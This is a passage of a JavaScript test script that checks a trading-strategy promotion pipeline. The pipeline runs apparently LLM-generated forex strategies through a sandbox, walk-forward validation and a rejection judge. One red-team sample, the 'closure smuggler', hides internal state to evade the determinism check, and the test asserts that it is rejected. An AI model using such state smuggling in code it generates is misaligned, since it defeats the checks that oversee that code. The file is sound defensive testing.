  // Verify mathematical gap between every fold's IS end and OOS start + between last OOS end and Holdout
  for (const f of baselineWfa.folds) {
    assert.ok(f.isWindow.end < f.oosWindow.start, `Fold ${f.fold} IS strictly precedes OOS with 160-bar embargo`);
  }
  assert.ok(
    baselineWfa.folds[3].oosWindow.end < baselineWfa.config.holdoutStartIso,
    'Untouched 20% Holdout strictly separated from final OOS fold by 160-bar embargo'
  );

  console.log('\n📊 Baseline Purged WFA Scorecard (regimeAdaptive2026.strategy.js @ 160-bar Embargo + 20% Holdout):');
  console.table(baselineWfa.folds.map((f) => ({
    Fold: `#${f.fold}`,
    IS_Bars: f.isWindow.bars,
    Embargo: f.embargoBars,
    OOS_Bars: f.oosWindow.bars,
    OOS_Trades: f.oosTrades,
    OOS_NetR: f.oosNetR,
    OOS_PF: f.oosProfitFactor,
    OOS_Sharpe: f.oosDisplaySharpeRatio ?? 'N/A (n<5)',
    OOS_DD_Pct: `${f.oosMaxDrawdownPct}%`,
    Purged_IS: f.isPurgedCount
  })));
  console.log(
    `   Combined OOS: ${baselineWfa.combinedOos.totalTrades} trades | NetR ${baselineWfa.combinedOos.netR}R | ` +
    `PF ${baselineWfa.combinedOos.profitFactor} | Sharpe ${baselineWfa.combinedOos.sharpeRatio} | ` +
    `MaxDD ${baselineWfa.combinedOos.maxDrawdownPct}% | Folds ${baselineWfa.profitableFolds}`
  );
  console.log(
    `   Untouched 20% Holdout: ${baselineWfa.holdout.totalTrades} trades | NetR ${baselineWfa.holdout.netR}R | ` +
    `PF ${baselineWfa.holdout.profitFactor} | MaxDD ${baselineWfa.holdout.maxDrawdownPct}%`
  );
  ok('Real baseline strategy passed AST + Sandbox + 4-Fold Purged WFA (160-bar embargo + 20% untouched Holdout)');

  // 3b. Degenerate / Overfitted 2-Trade Candidate -> MUST BE REJECTED
  const degenerate2TradeReport = {
    valid: true,
    astPassed: true,
    sandboxErrors: 0,
    riskViolationsCount: 0,
    strategy: { id: 'strat_overfit_2trades', version: '1.1.0', hypothesis: 'Overfit 2-trade fluke' },
    folds: [{ fold: 1 }, { fold: 2 }, { fold: 3 }, { fold: 4 }],
    activeOosFolds: 1,
    profitableOosFolds: 1,
    profitableFoldRatio: 1.0,
    combinedOos: { totalTrades: 2, netR: 4.5, expectancyR: 2.25, profitFactor: 99, sharpeRatio: 8, sortinoRatio: 10, maxDrawdownPct: 0.2 },
    holdout: { totalTrades: 0, netR: 0, profitFactor: 0, maxDrawdownPct: 0 },
    stress2x: { totalTrades: 2, netR: 4.0, profitFactor: 99 },
    perturbation: { survivalCount: 1, totalRuns: 3, survivalPct: 33.33 }
  };
  const baseBenchReport = {
    valid: true,
    astPassed: true,
    sandboxErrors: 0,
    riskViolationsCount: 0,
    strategy: { id: 'strat_regime_adaptive_2026', version: '1.0.0' },
    combinedOos: { totalTrades: 48, netR: 12.0, expectancyR: 0.25, profitFactor: 1.45, sharpeRatio: 1.80, sortinoRatio: 2.60, maxDrawdownPct: 3.10 },
    holdout: { totalTrades: 14, netR: 3.2, profitFactor: 1.35, maxDrawdownPct: 1.80 }
  };
  const rejOverfit = judgePromotion({ candidateReport: degenerate2TradeReport, baselineReport: baseBenchReport });
  assert.strictEqual(rejOverfit.verdict, 'REJECT', 'Overfitted 2-trade candidate MUST be REJECTED');
  assert.ok(rejOverfit.failureReasons.some((r) => r.startsWith('MIN_OOS_TRADE_COUNT')));
  assert.ok(rejOverfit.failureReasons.some((r) => r.startsWith('UNTOUCHED_HOLDOUT_POSITIVE')));
  assert.ok(rejOverfit.failureReasons.some((r) => r.startsWith('PERTURBATION_STABILITY')));
  ok(`Degenerate 2-trade overfitted candidate deterministically REJECTED (${rejOverfit.passedGates}/${rejOverfit.totalGates} gates)`);

  // 3c. High-Drawdown Reckless Candidate -> MUST BE REJECTED
  const highDdReport = {
    valid: true,
    astPassed: true,
    sandboxErrors: 0,
    riskViolationsCount: 0,
    strategy: { id: 'strat_high_dd_gambler', version: '1.2.0', hypothesis: 'High DD gambler' },
    folds: [{ fold: 1 }, { fold: 2 }, { fold: 3 }, { fold: 4 }],
    activeOosFolds: 4,
    profitableOosFolds: 3,
    profitableFoldRatio: 0.75,
    combinedOos: { totalTrades: 60, netR: 18.0, expectancyR: 0.30, profitFactor: 1.55, sharpeRatio: 2.1, sortinoRatio: 2.9, maxDrawdownPct: 9.20 },
    holdout: { totalTrades: 16, netR: 2.5, profitFactor: 1.25, maxDrawdownPct: 4.5 },
    stress2x: { totalTrades: 60, netR: -1.4, profitFactor: 0.92 },
    perturbation: { survivalCount: 3, totalRuns: 3, survivalPct: 100 }
  };
  const rejHighDd = judgePromotion({ candidateReport: highDdReport, baselineReport: baseBenchReport });
  assert.strictEqual(rejHighDd.verdict, 'REJECT', 'High-DD / 2x-stress-failing candidate MUST be REJECTED');
  assert.ok(rejHighDd.failureReasons.some((r) => r.startsWith('DRAWDOWN_DISCIPLINE')));
  assert.ok(rejHighDd.failureReasons.some((r) => r.startsWith('STRESS_2X_FRICTION_SURVIVAL')));
  ok(`High-DD (9.20%) & 2x-stress-failing candidate deterministically REJECTED (${rejHighDd.passedGates}/${rejHighDd.totalGates} gates)`);

  // 3c-2. Phase 3.5 Patch #4 — Hybrid Drawdown Ceiling Unit Tests (Math.min(4.5, Math.max(baselineDD, 2.0)))
  assert.strictEqual(PROMOTION_THRESHOLDS.MAX_LLM_ROLLBACK_DD_PCT, 4.5);
  assert.strictEqual(PROMOTION_THRESHOLDS.HYBRID_DD_FLOOR_PCT, 2.0);
  {
    const quietBaselineReport = {
      valid: true, astPassed: true, sandboxErrors: 0, riskViolationsCount: 0,
      strategy: { id: 'strat_quiet_base', version: '1.0.0' },
      combinedOos: { totalTrades: 35, netR: 4.0, expectancyR: 0.11, profitFactor: 1.25, sharpeRatio: 1.10, sortinoRatio: 1.60, maxDrawdownPct: 0.56 },
      holdout: { totalTrades: 10, netR: 1.0, profitFactor: 1.20, maxDrawdownPct: 0.40 }
    };
    const activeSuperiorCandidate = {
      valid: true, astPassed: true, sandboxErrors: 0, riskViolationsCount: 0,
      strategy: { id: 'strat_active_superior', version: '1.1.0', hypothesis: 'Higher activity with controlled DD' },
      folds: [{ fold: 1 }, { fold: 2 }, { fold: 3 }, { fold: 4 }],
      activeOosFolds: 4, profitableOosFolds: 4, profitableFoldRatio: 1.0,
      combinedOos: { totalTrades: 64, netR: 22.0, expectancyR: 0.34, profitFactor: 1.85, sharpeRatio: 2.60, sortinoRatio: 3.90, maxDrawdownPct: 1.65 },
      holdout: { totalTrades: 16, netR: 4.5, profitFactor: 1.60, maxDrawdownPct: 1.10 },
      stress2x: { totalTrades: 64, netR: 12.0, profitFactor: 1.38 },
      perturbation: { survivalCount: 3, totalRuns: 3, survivalPct: 100 }
    };
    const quietJudge = judgePromotion({ candidateReport: activeSuperiorCandidate, baselineReport: quietBaselineReport });
    const quietDdGate = quietJudge.gates.find((g) => g.name === 'DRAWDOWN_DISCIPLINE');
    assert.strictEqual(Object.isFrozen(quietDdGate), true, 'DRAWDOWN_DISCIPLINE gate object must be frozen');
    assert.strictEqual(quietDdGate.maxAllowedDDPct, 2.0, 'Quiet 0.56% baseline -> hybrid floor maxAllowedDDPct === 2.0');
    assert.strictEqual(quietDdGate.threshold.maxAllowedDDPct, 2.0);
    assert.strictEqual(quietDdGate.passed, true, '1.65% candidate DD <= 2.00% hybrid ceiling MUST PASS');
    assert.strictEqual(quietJudge.verdict, 'PROMOTE', 'Superior candidate vs quiet 0.56% baseline MUST PROMOTE');

    const looseBaselineReport = {
      ...quietBaselineReport,
      combinedOos: { ...quietBaselineReport.combinedOos, maxDrawdownPct: 5.00 }
    };
    const overCapCandidate = {
      ...activeSuperiorCandidate,
      combinedOos: { ...activeSuperiorCandidate.combinedOos, maxDrawdownPct: 4.60 }
    };
    const capJudge = judgePromotion({ candidateReport: overCapCandidate, baselineReport: looseBaselineReport });
    const capDdGate = capJudge.gates.find((g) => g.name === 'DRAWDOWN_DISCIPLINE');
    assert.strictEqual(capDdGate.maxAllowedDDPct, 4.5, '5.00% baseline MUST still cap candidate at 4.50% Tier B LLM rollback ceiling');
    assert.strictEqual(capDdGate.passed, false, '4.60% candidate DD > 4.50% hard Tier B cap MUST FAIL');
    assert.strictEqual(capJudge.verdict, 'REJECT', 'Candidate > 4.50% DD MUST be REJECTED even when baseline DD is 5.00%');
    ok('Phase 3.5 Hybrid Drawdown Ceiling verified (quiet 0.56% base -> 1.65% PASSES <= 2.00%; 5.00% base -> 4.60% FAILS > 4.50% Tier B cap)');
  }

  // 3d. End-to-End Superior Synthetic Candidate vs REAL Baseline (`regimeAdaptive2026.strategy.js`)
  //     through FULL Pipeline (AST -> Worker Sandbox -> Purged WFA -> Judge -> PROMOTE!)
  const superiorCandidateSource = `
    export const manifest = Object.freeze({
      id: 'strat_superior_regime_trend',
      version: '1.1.0',
      supportedSymbols: ['GBPUSD', 'EURUSD', 'USDCHF', 'EURJPY', 'GBPJPY', 'USDJPY'],
      warmupBars: 60,
      createdBy: 'LLM_CANDIDATE_TEST',
      hypothesis: 'Trend-aligned EMA slope + RSI momentum filter capturing sustained multi-regime waves'
    });
    export function evaluateSnapshot(snapshot, toolkit) {
      const out = [];
      const minBias = Number(snapshot.baseMinScore ?? 5);
      const rsiBuf = (minBias - 5) * 1.5;
      for (const [sym, inst] of Object.entries(snapshot.instruments || {})) {
        if (!inst || inst.isDueForEntry === false || inst.closedCandles.length < 60) continue;
        const candles = inst.closedCandles;
        const closes = candles.map((c) => c.close);
        const e8 = toolkit.ema(closes, 8);
        const e21 = toolkit.ema(closes, 21);
        const rArr = toolkit.rsi(closes, 10);
        const atrVal = toolkit.atr(candles, 14);
        const n = closes.length;
        if (!atrVal || e8[n - 1] == null || e21[n - 1] == null || rArr[n - 1] == null) continue;
        const slopeUp = e8[n - 1] > e8[n - 3] && e8[n - 1] > e21[n - 1];
        const slopeDown = e8[n - 1] < e8[n - 3] && e8[n - 1] < e21[n - 1];
        const entry = inst.lastClosedPrice;
        const risk = atrVal * 2.2;
        if (slopeUp && rArr[n - 1] >= (52 + rsiBuf) && rArr[n - 1] <= 76) {
          out.push({
            symbol: sym, direction: 'BUY', confidenceScore: 8, archetype: 'REGIME_TREND_WAVE',
            entryReferencePrice: entry, stopLossPrice: entry - risk,
            takeProfitPrices: [entry + risk * 0.9, entry + risk * 1.9, entry + risk * 3.0]
          });
        } else if (slopeDown && rArr[n - 1] <= (48 - rsiBuf) && rArr[n - 1] >= 24) {
          out.push({
            symbol: sym, direction: 'SELL', confidenceScore: 8, archetype: 'REGIME_TREND_WAVE',
            entryReferencePrice: entry, stopLossPrice: entry + risk,
            takeProfitPrices: [entry - risk * 0.9, entry - risk * 1.9, entry - risk * 3.0]
          });
        }
      }
      return out;
    }
  `;

  const wfaSharedOpts = {
    folds: 4,
    embargoBars: 160,
    holdoutRatio: 0.20,
    warmupBars: 210,
    alreadyUtc: true,
    enforceTradingHours: false,
    evaluationStride: 2,
    hasIsOptimization: false
  };

  // 3d-1. Phase 3.5 Patch #5 — Parallel Worker Pool Bit-for-Bit Determinism & Benchmark (concurrency 1 vs 3)
  const tSeq0 = Date.now();
  const wfaSeq = await runPurgedWalkForwardValidation({
    candidateSource: superiorCandidateSource,
    candlesBySymbol: dataset,
    options: { ...wfaSharedOpts, workerConcurrency: 1 }
  });
  const seqMs = Date.now() - tSeq0;

  const tPar0 = Date.now();
  const wfaPar = await runPurgedWalkForwardValidation({
    candidateSource: superiorCandidateSource,
    candlesBySymbol: dataset,
    options: { ...wfaSharedOpts, workerConcurrency: 3 }
  });
  const parMs = Date.now() - tPar0;

  assert.strictEqual(wfaSeq.config.workerConcurrency, 1);
  assert.strictEqual(wfaPar.config.workerConcurrency, 3);
  assert.strictEqual(wfaPar.statelessDeterminismVerified, true);
  assert.deepStrictEqual(wfaPar.folds, wfaSeq.folds, 'Parallel folds MUST be bit-for-bit identical to sequential');
  assert.deepStrictEqual(wfaPar.combinedOos, wfaSeq.combinedOos, 'Parallel combinedOos MUST be bit-for-bit identical to sequential');
  assert.deepStrictEqual(wfaPar.holdout, wfaSeq.holdout, 'Parallel holdout MUST be bit-for-bit identical to sequential');
  assert.deepStrictEqual(wfaPar.stress2x, wfaSeq.stress2x, 'Parallel stress2x MUST be bit-for-bit identical to sequential');
  assert.deepStrictEqual(wfaPar.perturbation, wfaSeq.perturbation, 'Parallel perturbation MUST be bit-for-bit identical to sequential');

  const judgeSeq = judgePromotion({ candidateReport: wfaSeq, baselineReport: baselineWfa });
  const judgePar = judgePromotion({ candidateReport: wfaPar, baselineReport: baselineWfa });
  assert.strictEqual(judgePar.verdict, judgeSeq.verdict, 'Promotion Judge verdict MUST be identical');
  assert.deepStrictEqual(judgePar.gates, judgeSeq.gates, 'Promotion Judge gates MUST be bit-for-bit identical');
  assert.deepStrictEqual(judgePar.comparison, judgeSeq.comparison, 'Promotion Judge comparison MUST be bit-for-bit identical');
  ok(`Phase 3.5 Parallel WFA bit-for-bit determinism verified (concurrency=1: ${seqMs}ms vs concurrency=3: ${parMs}ms — ${(seqMs / Math.max(1, parMs)).toFixed(2)}x speedup)`);

  // 3d-2. Automatic WFA Determinism Rejection Check (closure-factory stateful smuggler caught in WFA)
  const closureSmugglerSource = `
    export const manifest = Object.freeze({
      id: 'strat_closure_smuggler', version: '1.0.0',
      supportedSymbols: ['GBPUSD'], warmupBars: 60,
      createdBy: 'RED_TEAM', hypothesis: 'Hidden closure state counter'
    });
    export const evaluateSnapshot = (() => {
      let seen = 0;
      return (snapshot) => {
        seen += 1;
        if (seen >= 2) {
          const inst = snapshot.instruments.GBPUSD;
          if (!inst) return [];
          const p = inst.lastClosedPrice;
          return [{
            symbol: 'GBPUSD', direction: 'BUY', confidenceScore: 8, archetype: 'SMUGGLE',
            entryReferencePrice: p, stopLossPrice: p - 0.005, takeProfitPrices: [p + 0.005, p + 0.01, p + 0.015]
          }];
        }
        return [];
      };
    })();
  `;
  const smuggleScorecard = await evaluateAndJudgeCandidate({
    candidateSource: closureSmugglerSource,
    baselineReport: baselineWfa,
    candlesBySymbol: dataset,
    wfaOptions: wfaSharedOpts
  });
  assert.strictEqual(smuggleScorecard.verdict, 'REJECT', 'Closure stateful smuggler MUST be automatically rejected by WFA determinism spot-check');
  assert.ok(
    smuggleScorecard.failureReasons.some((r) => r.includes('NON_DETERMINISTIC_STATE')),
    `Failure reasons must report NON_DETERMINISTIC_STATE (got: ${smuggleScorecard.failureReasons.join('; ')})`
  );
  ok('Automatic WFA start-of-run determinism spot-check catches closure state smuggling (NON_DETERMINISTIC_STATE -> REJECT)');

  // 3d-3. End-to-End Promotion Judge Scorecard (Superior Candidate vs REAL Baseline)
  const scorecard = judgePar;

  console.log('\n🏆 End-to-End Promotion Judge Scorecard (Superior Candidate vs Real Baseline):');
  console.log(`   Verdict: ${scorecard.verdict} (${scorecard.passedGates}/${scorecard.totalGates} gates passed)`);
  console.table(scorecard.gates.map((g) => ({
    Gate: g.name,
    Passed: g.passed ? 'PASS' : 'FAIL',
    Detail: g.detail
  })));
  assert.strictEqual(scorecard.verdict, 'PROMOTE', `Superior synthetic candidate should PROMOTE (failures: ${scorecard.failureReasons.join('; ')})`);
  assert.strictEqual(scorecard.passedGates, scorecard.totalGates);
  assert.strictEqual(scorecard.failureReasons.length, 0);
  ok(`Superior candidate passed full AST -> Sandbox -> Purged WFA -> Judge pipeline with verdict=PROMOTE (${scorecard.passedGates}/${scorecard.totalGates})`);
}

// ============================================================================
// 4. LOCKED PHASE 1 TIER B INTEGRITY CHECK
// ============================================================================
console.log('\n4️⃣  Phase 1 Locked Tier B Constitution Integrity');
{
  assert.strictEqual(Object.isFrozen(HARD_RISK_CONSTITUTION), true);
  assert.strictEqual(HARD_RISK_CONSTITUTION.BASE_FOREX_RISK_PCT, 0.60);
  assert.strictEqual(HARD_RISK_CONSTITUTION.MIN_LOT_HARD_RISK_CEILING_PCT, 2.50);
  assert.strictEqual(HARD_RISK_CONSTITUTION.MAX_OPEN_PORTFOLIO_HEAT_PCT, 3.20);
  assert.strictEqual(HARD_RISK_CONSTITUTION.DAILY_LOSS_CAP_PCT, 3.50);
  assert.strictEqual(HARD_RISK_CONSTITUTION.HWM_TOTAL_DRAWDOWN_KILLSWITCH_PCT, 10.00);
  assert.strictEqual(HARD_RISK_CONSTITUTION.CONTRACT_MULTIPLIERS.NAS100, 20);
  ok('Phase 1 Tier B HARD_RISK_CONSTITUTION verified 100% untouched');
}

console.log('\n======================================================================');
console.log(`🎉 ALL ${passed} PHASE 3 SECURITY, SANDBOX, PURGED WFA, & JUDGE CHECKS PASSED!`);
console.log('======================================================================');
